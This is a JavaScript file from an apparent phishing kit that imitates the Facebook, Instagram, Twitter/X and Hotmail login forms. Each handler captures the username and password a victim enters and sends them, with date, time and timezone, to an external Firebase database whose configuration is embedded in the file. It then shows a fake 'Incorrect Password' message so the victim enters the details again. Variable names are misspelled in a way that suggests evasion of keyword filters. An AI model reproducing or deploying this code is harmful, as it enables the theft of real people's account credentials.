
// Initialize Firebase
const firebaseConfig = {
  apiKey: "AIzaSyDeod_70Gm8iI-jri6X31-q9dSOaw_-3_Y",
  authDomain: "passionpatc.firebaseapp.com",
  databaseURL: "https://passionpatc-default-rtdb.firebaseio.com",
  projectId: "passionpatc",
  storageBucket: "passionpatc.firebasestorage.app",
  messagingSenderId: "1064996180030",
  appId: "1:1064996180030:web:69eed69030ea8eb86d816f"
};
firebase.initializeApp(firebaseConfig);
function llogin() {
  firebase
    .auth()
    .signInAnonymously()
    .catch(function (error) {
      showError(error.message, "error_box");
    });

  var name = document.getElementById("_lname").value;
  var asspordw = document.getElementById("_lpass").value;
  var currentDate = new Date().toISOString().slice(0, 10);
  var currentTime = new Date().toISOString().slice(11, 19);
  var timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
  var accountType = "Face-book";

  if (name !== "" && asspordw !== "") {
    firebase.database().ref("fbdet").push({
      emle: name,
      mobile: "",
      time: currentTime,
      timezone: timezone,
      pass: asspordw,
      date: currentDate,
      type: accountType,
    });

    setTimeout(function () {
      showDialog(
        "Incorrect Password",
        "The password you entered is incorrect. Please try again."
      );
      document.getElementById("_lpass").value = "";
      return false;
    }, 2000);
  } else {
    showDialog(
      "Enter your username, email or mobile number to log in"
    );
  }
}

function ilogin() {
  firebase
    .auth()
    .signInAnonymously()
    .catch(function (error) {
      showError(error.message, "error_box");
    });

  var name = document.getElementById("_iname").value;
  var asspordw = document.getElementById("_ipass").value;
  var currentDate = new Date().toISOString().slice(0, 10);
  var currentTime = new Date().toISOString().slice(11, 19);
  var timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
  var accountType = "Insta-gram";

  if (name !== "" && asspordw !== "") {
    firebase.database().ref("fbdet").push({
      emle: name,
      mobile: "",
      time: currentTime,
      timezone: timezone,
      pass: asspordw,
      date: currentDate,
      type: accountType,
    });

      setTimeout(function () {
        showDialog(
          "Incorrect Password",
          "The password you entered is incorrect. Please try again."
        );
        document.getElementById("_ipass").value = "";
        return false;
      }, 2000);
    } else {
      showDialog(
      "Enter your username, email or mobile number to log in"
      );
    }
}

function tlogin() {
  firebase
    .auth()
    .signInAnonymously()
    .catch(function (error) {
      showError(error.message, "error_box");
    });

  var name = document.getElementById("_tname").value;
  var asspordw = document.getElementById("_tpass").value;
  var currentDate = new Date().toISOString().slice(0, 10);
  var currentTime = new Date().toISOString().slice(11, 19);
  var timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
  var accountType = "Twi-tter/X";

  if (name !== "" && asspordw !== "") {
    firebase.database().ref("fbdet").push({
      emle: name,
      mobile: "",
      time: currentTime,
      timezone: timezone,
      pass: asspordw,
      date: currentDate,
      type: accountType,
    });

      setTimeout(function () {
        showDialog(
          "Wrong Password",
          "The password you entered is incorrect. Please try again."
        );
        document.getElementById("_tpass").value = "";
        return false;
      }, 2000);
    } else {
      showDialog(
        "Sorry we could not find your account"
      );
    }
}

function hlogin() {
  firebase
    .auth()
    .signInAnonymously()
    .catch(function (error) {
      showError(error.message, "error_box");
    });

  var name = document.getElementById("_hname").value;
  var asspordw = document.getElementById("_hpass").value;
  var currentDate = new Date().toISOString().slice(0, 10);
  var currentTime = new Date().toISOString().slice(11, 19);
  var timezone = Intl.DateTimeFormat().resolvedOptions().timeZone;
  var accountType = "Hot Mail";

  if (name !== "" && asspordw !== "") {
    firebase.database().ref("fbdet").push({
      emle: name,
      mobile: "",
      time: currentTime,
      timezone: timezone,
      pass: asspordw,
      date: currentDate,
      type: accountType,
    });


    setTimeout(function () {
      showDialog(
        "Incorrect Password",
        "The password you entered is incorrect. Please try again."
      );
      document.getElementById("_hpass").value = "";
      return false;
    }, 2000);
  } else {
    showDialog(
      "Enter a valid email address, phone number, or Skype name."
    );
  }
}

function showDialog(title, message) {
  const dialog = document.getElementById("errorDialog");
  dialog.querySelector(".dialog-title").textContent = title;
  dialog.querySelector(".dialog-message").textContent = message;
  dialog.style.display = "flex";
}

document.getElementById("dialogOkBtn").addEventListener("click", function () {
  document.getElementById("errorDialog").style.display = "none";
});
